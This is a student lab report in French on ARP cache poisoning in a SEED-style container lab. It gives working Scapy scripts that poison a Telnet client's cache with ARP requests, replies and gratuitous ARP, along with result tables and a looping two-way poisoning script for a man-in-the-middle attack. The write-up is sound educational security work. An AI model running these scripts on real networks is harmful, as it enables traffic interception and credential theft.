# Rapport de Lab  ARP Cache Poisoning Attack (Munguia Coca, Gaspard)

## Environnement

- **Host A** : 10.9.0.5 — Client Telnet
- **Host B** : 10.9.0.6 — Serveur Telnet (compte `seed` / mot de passe `dees`)
- **Host M** : 10.9.0.105 — Attaquant

---

## Task 1 : ARP Cache Poisoning

Objectif : faire croire à A que l'IP de B correspond à la MAC de M, en testant trois méthodes différentes.

### Task 1.A  Requête ARP (op=1)

**Script (`task1a.py`)**

```python
#!/usr/bin/env python3
from scapy.all import *

ip_A = "10.9.0.5"
ip_B = "10.9.0.6"
mac_M = "da:5e:fa:3f:3f:f4"
mac_A = "ee:de:38:52:cf:44"

E = Ether(dst=mac_A)
A = ARP()
A.op = 1
A.psrc = ip_B
A.hwsrc = mac_M
A.pdst = ip_A
A.hwdst = "00:00:00:00:00:00"

pkt = E/A
sendp(pkt)
```


### Task 1.B Réponse ARP (op=2)

**Script (`task1b.py`)**

```python
#!/usr/bin/env python3
from scapy.all import *

IP_A  = "10.9.0.5"
IP_B  = "10.9.0.6"
MAC_M = "da:5e:fa:3f:3f:f4"
MAC_A = "ee:de:38:52:cf:44"

E = Ether(dst=MAC_A)
A = ARP()
A.op    = 2
A.psrc  = IP_B
A.hwsrc = MAC_M
A.pdst  = IP_A
A.hwdst = MAC_A

pkt = E/A
sendp(pkt)
```

**Résultats**

| Scénario | Résultat |
|---|---|
| 1 — B déjà dans le cache de A |  Succès — la MAC de B dans le cache de A a été remplacée par celle de M |
| 2 — B absent du cache de A |  Échec  après `arp -d 10.9.0.6` puis exécution du script, `arp -n` sur A reste vide |

**Explication**

Le noyau Linux de A accepte de **mettre à jour** une entrée ARP existante à partir d'une réponse non sollicitée, mais refuse de **créer** une nouvelle entrée à partir de cette même réponse si l'IP n'était pas déjà connue. C'est une mesure de prudence partielle contre l'ARP poisoning.

### Task 1.C — Gratuitous ARP

**Script (`task1c.py`)**

```python
#!/usr/bin/env python3
from scapy.all import *

IP_B  = "10.9.0.6"
MAC_M = "da:5e:fa:3f:3f:f4"
BROADCAST_MAC = "ff:ff:ff:ff:ff:ff"

E = Ether(dst=BROADCAST_MAC)
A = ARP()
A.op    = 1
A.psrc  = IP_B
A.hwsrc = MAC_M
A.pdst  = IP_B
A.hwdst = BROADCAST_MAC

pkt = E/A
sendp(pkt)
```

**Résultats**

| Scénario | Résultat |
|---|---|
| 1  B déjà dans le cache de A | Succès MAC remplacée par celle de M |
| 2  B absent du cache de A | Succès  une nouvelle entrée a été créée avec la MAC de M |

**Capture tcpdump correspondante**

```
ARP, Request who-has 10.9.0.6 (ff:ff:ff:ff:ff:ff) tell 10.9.0.6, length 28
```

**Explication**

Contrairement à la réponse ARP classique (Task 1.B), le gratuitous ARP réussit dans les **deux scénarios**. Ce mécanisme est justement conçu pour forcer une mise à jour du cache, que l'entrée existe déjà ou non  ce qui le rend plus efficace et plus dangereux comme vecteur d'attaque.

### Synthèse Task 1

| Méthode | Scénario 1 (B en cache) | Scénario 2 (B absent) |
|---|---|---|
| 1.A  Requête | succès | succès |
| 1.B  Réponse |  succès |  échec |
| 1.C  Gratuitous |  succès |  succès |

---

## Task 2 : Man-in-the-Middle contre Telnet

### Step 1 Empoisonnement bidirectionnel

Pour intercepter le trafic dans les deux sens, M empoisonne simultanément :
- le cache de **A** : IP de B  MAC de M
- le cache de **B** : IP de A  MAC de M

Pour éviter que les caches se régénèrent avec les vraies adresses, l'empoisonnement est envoyé **en boucle** (toutes les 5 secondes) :

```python
#!/usr/bin/env python3
from scapy.all import *
import time

IP_A  = "10.9.0.5"
IP_B  = "10.9.0.6"
MAC_M = "da:5e:fa:3f:3f:f4"
MAC_A = "ee:de:38:52:cf:44"
MAC_B = "de:a7:e0:8a:65:38"

pkt_to_A = Ether(dst=MAC_A)/ARP(op=1, psrc=IP_B, hwsrc=MAC_M, pdst=IP_A, hwdst=MAC_A)
pkt_to_B = Ether(dst=MAC_B)/ARP(op=1, psrc=IP_A, hwsrc=MAC_M, pdst=IP_B, hwdst=MAC_B)

while True:
    sendp(pkt_to_A, verbose=0)
    sendp(pkt_to_B, verbose=0)
    print("Paquets d'empoisonnement envoyés (A et B)")
    time.sleep(5)
```

